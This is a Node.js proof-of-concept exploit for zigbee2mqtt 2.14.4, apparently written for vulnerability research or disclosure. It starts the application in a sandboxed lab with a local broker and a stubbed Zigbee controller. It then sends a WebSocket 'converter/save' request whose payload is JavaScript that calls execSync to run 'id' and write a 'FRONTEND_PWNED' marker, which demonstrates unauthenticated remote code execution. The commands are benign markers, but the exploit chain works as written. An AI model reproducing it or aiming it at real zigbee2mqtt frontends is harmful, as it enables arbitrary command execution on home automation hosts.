import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createRequire } from "node:module";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const packageDir = process.env.ZIGBEE2MQTT_PACKAGE_DIR;
if (!packageDir || !existsSync(join(packageDir, "package.json"))) {
  console.error("Set ZIGBEE2MQTT_PACKAGE_DIR to an install of zigbee2mqtt@2.14.4");
  process.exit(1);
}
const packageJson = JSON.parse(readFileSync(join(packageDir, "package.json"), "utf8"));
if (packageJson.version !== "2.14.4") {
  console.error(`Expected zigbee2mqtt@2.14.4, found ${packageJson.version}`);
  process.exit(1);
}

const require = createRequire(join(packageDir, "package.json"));
const WebSocket = require("ws");
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync("/tmp/opencode/z2m-frontend-repro-");
const dataDir = join(lab, "data");
mkdirSync(dataDir);
const markerPath = join(lab, "frontend-rce-marker.txt");
const idPath = join(lab, "frontend-rce-id.txt");

const brokerPath = join(lab, "broker.mjs");
writeFileSync(
  brokerPath,
  `import net from "node:net";
import { createRequire } from "node:module";
const require = createRequire(${JSON.stringify(join(packageDir, "package.json"))});
const { Aedes } = require("aedes");
const aedes = new Aedes();
await aedes.listen();
const server = net.createServer(aedes.handle);
await new Promise((resolve) => server.listen(1883, "127.0.0.1", resolve));
console.log("broker ready on 127.0.0.1:1883");
`,
);

const shimPath = join(lab, "herdsman-shim.cjs");
writeFileSync(
  shimPath,
  `const zh = require(${JSON.stringify(join(packageDir, "..", "zigbee-herdsman"))});
const coordinatorEndpoint = { ID: 1, deviceIeeeAddress: "0x00124b0000000001" };
const coordinator = {
  ieeeAddr: "0x00124b0000000001",
  type: "Coordinator",
  networkAddress: 0,
  manufacturerID: 1,
  endpoints: [coordinatorEndpoint],
  isDeleted: false,
};
zh.Controller.prototype.start = async function () { return "resumed"; };
zh.Controller.prototype.stop = async function () {};
zh.Controller.prototype.getCoordinatorVersion = async function () { return { type: "zStack3x0", revision: 1 }; };
zh.Controller.prototype.getNetworkParameters = async function () {
  return {
    panID: this.options.network.panID,
    extendedPanID: this.options.network.extendedPanID,
    channel: this.options.network.channelList[0],
    nwkUpdateID: 1,
  };
};
zh.Controller.prototype.getPermitJoin = function () { return false; };
zh.Controller.prototype.getPermitJoinEnd = function () { return undefined; };
zh.Controller.prototype.permitJoin = async function () {};
zh.Controller.prototype.getDevices = function () { return []; };
zh.Controller.prototype.getDevicesIterator = function* () {};
zh.Controller.prototype.getDevicesByType = function (type) { return type === "Coordinator" ? [coordinator] : []; };
zh.Controller.prototype.getDeviceByIeeeAddr = function () { return undefined; };
zh.Controller.prototype.getDeviceByNetworkAddress = function () { return undefined; };
zh.Controller.prototype.getGroups = function () { return []; };
zh.Controller.prototype.getGroupsIterator = function* () {};
zh.Controller.prototype.getGroupByID = function () { return undefined; };
`,
);

writeFileSync(
  join(dataDir, "configuration.yaml"),
  `version: 5
frontend:
    enabled: true
    port: 8080
mqtt:
    base_topic: zigbee2mqtt
    server: mqtt://127.0.0.1:1883
serial:
    port: tcp://127.0.0.1:1
    adapter: zstack
advanced:
    channel: 11
    network_key: [1, 3, 5, 7, 9, 11, 13, 15, 0, 2, 4, 6, 8, 10, 12, 13]
    pan_id: 6754
    ext_pan_id: [221, 221, 221, 221, 221, 221, 221, 221]
    log_level: info
homeassistant:
    enabled: false
`,
);

const broker = spawn(process.execPath, [brokerPath], {
  cwd: lab,
  env: { PATH: process.env.PATH, HOME: lab },
  detached: true,
  stdio: ["ignore", "pipe", "pipe"],
});
let brokerOutput = "";
broker.stdout.on("data", (chunk) => (brokerOutput += chunk));
broker.stderr.on("data", (chunk) => (brokerOutput += chunk));

const server = spawn(process.execPath, [join(packageDir, "cli.js")], {
  cwd: lab,
  env: {
    PATH: process.env.PATH,
    HOME: lab,
    ZIGBEE2MQTT_DATA: dataDir,
    NODE_OPTIONS: `--require ${shimPath}`,
  },
  detached: true,
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
server.stdout.on("data", (chunk) => (serverOutput += chunk));
server.stderr.on("data", (chunk) => (serverOutput += chunk));

const stopProcess = async (child) => {
  try {
    process.kill(-child.pid, "SIGTERM");
  } catch {}
  await new Promise((resolve) => {
    if (child.exitCode !== null) {
      resolve();
      return;
    }
    const timer = setTimeout(() => {
      try {
        process.kill(-child.pid, "SIGKILL");
      } catch {}
      resolve();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
};

const sendSaveRequest = () =>
  new Promise((resolve, reject) => {
    const socket = new WebSocket(`ws://${hostAddress}:8080/api`);
    const payload = {
      name: "pwn.cjs",
      code: `const {execSync}=require('node:child_process'); execSync(${JSON.stringify(
        `id > ${idPath} && echo FRONTEND_PWNED > ${markerPath}`,
      )}); module.exports={model:'PWN',vendor:'PWN',description:'PWN',exposes:[]};`,
    };
    const timer = setTimeout(() => {
      socket.terminate();
      reject(new Error("Timed out waiting for bridge/response/converter/save"));
    }, 10000);
    socket.on("open", () => {
      socket.send(JSON.stringify({ topic: "bridge/request/converter/save", payload }));
    });
    socket.on("message", (data) => {
      const text = data.toString();
      if (text.includes("bridge/response/converter/save")) {
        clearTimeout(timer);
        socket.close();
        resolve(text);
      }
    });
    socket.on("error", (error) => {
      clearTimeout(timer);
      reject(error);
    });
  });

try {
  const deadline = Date.now() + 30000;
  let isReady = false;
  while (Date.now() < deadline) {
    if (broker.exitCode !== null) throw new Error(`broker exited: ${brokerOutput}`);
    if (server.exitCode !== null) throw new Error(`zigbee2mqtt exited: ${serverOutput}`);
    if (serverOutput.includes("Zigbee2MQTT started!")) {
      isReady = true;
      break;
    }
    await new Promise((resolve) => setTimeout(resolve, 200));
  }
  if (!isReady) {
    throw new Error(`zigbee2mqtt did not start: ${serverOutput.split("\n").slice(-20).join("\n")}`);
  }
  console.log(`listener=http://${hostAddress}:8080/api`);
  console.log(
    `configLog=${JSON.stringify(
      serverOutput
        .split("\n")
        .find((line) => line.includes("enable_external_js") || line.includes("Started frontend")),
    )}`,
  );
  console.log(`markerBeforeSave=${existsSync(markerPath) ? "PRESENT" : "ABSENT"}`);

  const response = await sendSaveRequest();
  console.log(`saveResponse=${response}`);

  const markerDeadline = Date.now() + 10000;
  while (Date.now() < markerDeadline && !existsSync(markerPath)) {
    await new Promise((resolve) => setTimeout(resolve, 100));
  }
  console.log(
    `markerAfterSave=${existsSync(markerPath) ? readFileSync(markerPath, "utf8").trim() : "ABSENT"}`,
  );
  console.log(`rceId=${existsSync(idPath) ? readFileSync(idPath, "utf8").trim() : "ABSENT"}`);
  console.log(
    `startupLog=${JSON.stringify(
      serverOutput
        .split("\n")
        .filter(
          (line) =>
            line.includes("Started frontend") ||
            line.includes("Loaded external converter") ||
            line.includes("Zigbee2MQTT started!"),
        ),
    )}`,
  );
} finally {
  await stopProcess(server);
  await stopProcess(broker);
  rmSync(lab, { recursive: true, force: true });
}
